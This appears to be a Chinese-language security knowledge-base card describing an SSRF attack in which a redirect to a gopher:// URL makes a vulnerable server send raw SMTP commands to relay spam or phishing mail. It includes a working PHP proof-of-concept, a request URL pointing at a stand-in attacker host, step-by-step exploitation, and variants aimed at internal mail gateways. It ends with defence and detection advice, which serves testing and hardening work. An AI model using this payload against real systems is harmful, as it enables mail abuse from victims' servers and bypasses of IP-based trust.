---
id: web-generic-ssrf-gopher-smtp-mail-relay-spam
title: SSRF 经 gopher 打 SMTP 25 代发邮件：302 Location 指向 gopher:// 并用 %0A 拼接 HELO/MAIL FROM/RCPT TO/DATA 指令
type: scenario
domain: web
path: web/generic/ssrf
technique: ssrf-gopher-smtp-mail-relay
tags:
- ssrf
- gopher
- smtp
- mail
- redirect
- php
- protocol-smuggling
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1368
  verified_at: '2026-12-18T17:08:08+08:00'
  notes: '已对照原文全文与 2 张图核对：PHP 页面 commands 数组（HELO test.org / MAIL FROM: <admin@server.com> / RCPT TO: <bit-bucket@test.smtp.org> / DATA / Test mail / .）、implode(%0A)、header(Location: gopher://test.smtp.org:25/_) 及 ?url=http://attacker.com/ssrf/gopher.php 入口与原文逐字一致；原文为盲 SSRF 演示环境的可行性说明、未在特定产品验证，卡片已注明；PoC 未执行；原文无版本信息，未设 affected_versions。'
url: /docs/web/generic/ssrf/web-generic-ssrf-gopher-smtp-mail-relay-spam/
draft: false
kb_aliases:
- gopher SMTP SSRF
- SSRF 发邮件
- SSRF 垃圾邮件
- gopher 25 端口 SMTP
- Location gopher 跳转发信
- ssrf gopher smtp mail relay
---

## 一句话结论

当 SSRF 入口只能提交 http(s) URL、但底层 HTTP 客户端跟随重定向且支持 gopher 协议时，可以让被 SSRF 的服务器去请求攻击者页面，该页面返回 `Location: gopher://<smtp-host>:25/_<SMTP 命令>`（命令用 `%0A` 连接）；客户端随即按 gopher 协议把 `HELO`/`MAIL FROM`/`RCPT TO`/`DATA` 等原始 SMTP 报文发到 25 端口，从而以目标服务器 IP 代发邮件（垃圾邮件/钓鱼）。

## 原理

- gopher URL 中 `/_` 之后的部分会被客户端 percent-decode 后原样写入目标 TCP 连接，等于“任意 TCP 报文发送器”。对 25 端口来说，就是手工发起一次 SMTP 会话。
- HTTP 客户端“跟随 3xx 重定向 + 重定向协议未收窄”的行为，把原本只能提交 http(s) 的入口变成 gopher 发送器：攻击者只需一个返回 302 的 PHP 页面，由被 SSRF 的服务器去请求它，客户端随后按 `Location` 发起 gopher 连接。协议切换发生在入口校验之后，因此入口对 `gopher://` 的协议限制被绕过。
- SMTP 是行协议，用 `%0A`（LF）分隔每条命令即可拼出会话：`HELO test.org` → `MAIL FROM: <admin@server.com>` → `RCPT TO: <bit-bucket@test.smtp.org>` → `DATA` → 正文 → `.`（单独一行结束 DATA）。不少 MTA 容忍 LF 而不强制 CRLF。
- 发件域写 `test.org` 无需真实拥有（除非对方做 SPF/DKIM 校验）；原文用 test.smtp.org 的一次性收件地址（bit-bucket）演示。成功时邮件来自被害服务器出口 IP，可借其发信声誉、或绕过基于源 IP 的信任/白名单限制。
- 原文为演示性说明（Ruby Sinatra 的 `open params[:url]` 盲 SSRF 环境），未在特定产品上验证；能否成立取决于服务端客户端是否跟随重定向、是否允许 gopher、到 25 端口是否出网可达。

## 触发条件

- SSRF 入口的 HTTP 客户端会跟随 3xx 重定向，且重定向协议未限制为 http/https（如 PHP curl 未设 `CURLOPT_REDIR_PROTOCOLS`，libcurl 默认放行 gopher；或入口允许 gopher）。
- 出口到目标 SMTP 服务器 25 端口可达（可直连外部 MTA，也可打内网邮件服务/邮件网关）。
- 出口 IP 未被目标 MTA 黑名单拒绝、发件域未被 SPF 拒绝；打内网/信任源 IP 的邮件网关更易成功。
- 攻击者可托管返回 302 `Location` 的页面。

## 利用步骤

1. 在攻击者 VPS 放置 `gopher.php`，用 `header('Location: gopher://...')` 生成 302。
2. 把该页面 URL 提交给 SSRF 参数：`https://example.com/ssrf.php?url=http://attacker.com/ssrf/gopher.php`。
3. SSRF 服务端请求 gopher.php → 收到 302 → 客户端按 gopher 协议连到 SMTP 25，把 `%0A` 分隔的命令依次发出：`HELO` → `MAIL FROM` → `RCPT TO` → `DATA` → 正文 → `.`。
4. 在收件箱确认邮件，或抓包确认来源 IP 是目标服务器。
5. 变体：把目标换成内网 SMTP/邮件网关（未授权投递内部邮件）；把 `MAIL FROM`/`RCPT TO` 改成目标域地址以通过收件白名单。

## PoC

```php
<?php
$commands = array(
    'HELO test.org',
    'MAIL FROM: <admin@server.com>',
    'RCPT TO: <bit-bucket@test.smtp.org>',
    'DATA',
    'Test mail',
    '.'
);
$payload = implode('%0A', $commands);
header('Location: gopher://test.smtp.org:25/_'.$payload);
?>
```

```text
# 让 SSRF 入口去请求上面的页面
https://example.com/ssrf.php?url=http://attacker.com/ssrf/gopher.php

# 实际发到 SMTP 25 的 gopher 报文（percent-decode 后）
HELO test.org
MAIL FROM: <admin@server.com>
RCPT TO: <bit-bucket@test.smtp.org>
DATA
Test mail
.
```

## 变体与关联

- 变体：直接把 SSRF 参数改成 `gopher://<内网IP>:25/_...`（入口未拦截 gopher 协议时），或先 gopher 打内网 25 做端口探测。
- 变体：gopher 同理可打 110/143（POP3/IMAP）、587（submission，需 AUTH）；其他常见 gopher 利用面见同目录 Redis/MySQL/PostgreSQL/FastCGI 各卡。
- 关联：[[web-generic-ssrf-curl-redirect-protocol-surface-suffix-whitelist-bypass]] 讲 302 → gopher 的协议面（PHP curl 重定向协议未收窄）；本卡讲 gopher 打 SMTP 的具体报文与代发邮件用法。
- 关联：[[web-generic-ssrf-gopher-post-internal-post-endpoint]]、[[web-generic-ssrf-redirect-gopher-localhost-portscan-omi]] 等 gopher/302 系列卡。
- 边界：SMTP 服务器严格校验 CRLF、要求 EHLO 能力协商或 AUTH、做 SPF/DKIM/DMARC，以及云厂商默认封禁出站 25 端口时，都会导致失败。

## 检测与防御

- 防御：HTTP 客户端收窄重定向协议（PHP `CURLOPT_REDIR_PROTOCOLS` 仅 HTTP/HTTPS），禁用 gopher/dict 等不需要的 handler；SSRF 校验对每一跳重定向重新执行并限制目标 IP；封禁出站 25/465/587。
- 检测：Web 进程发起对 25 端口的连接（非本机邮件服务）、URL 或 `Location` 出现 `gopher://`/非 http(s) 协议；SMTP 日志里 HELO 域与发件人不属于本域。
